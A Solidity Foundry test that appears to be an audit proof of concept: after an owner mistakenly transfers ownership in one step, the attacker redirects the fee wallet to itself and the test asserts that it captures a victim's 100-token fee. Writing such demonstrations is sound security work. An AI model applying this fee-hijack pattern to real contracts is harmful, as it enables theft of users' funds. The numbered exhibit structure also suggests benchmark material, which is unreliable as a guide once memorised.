// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_9108_L06_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM = address(0xB0B);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        // owner mistakenly transfers ownership to attacker (single-step)
        blueprint.transferOwnership(ATTACKER);

        // attacker as new owner redirects fee wallet to self
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // attacker also sets zero cost for attacker-controlled token
        MockERC20 attackerToken = new MockERC20();
        vm.startPrank(ATTACKER);
        blueprint.addPaymentAddress(address(attackerToken));
        blueprint.setCreateAgentTokenCost(address(attackerToken), 0);
        vm.stopPrank();

        // victim creates agent paying fee -> goes to attacker
        uint256 balBefore = mockToken.balanceOf(ATTACKER);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(ATTACKER);
        assertEq(balAfter - balBefore, 100e18, "attacker did not capture fee");
    }
}
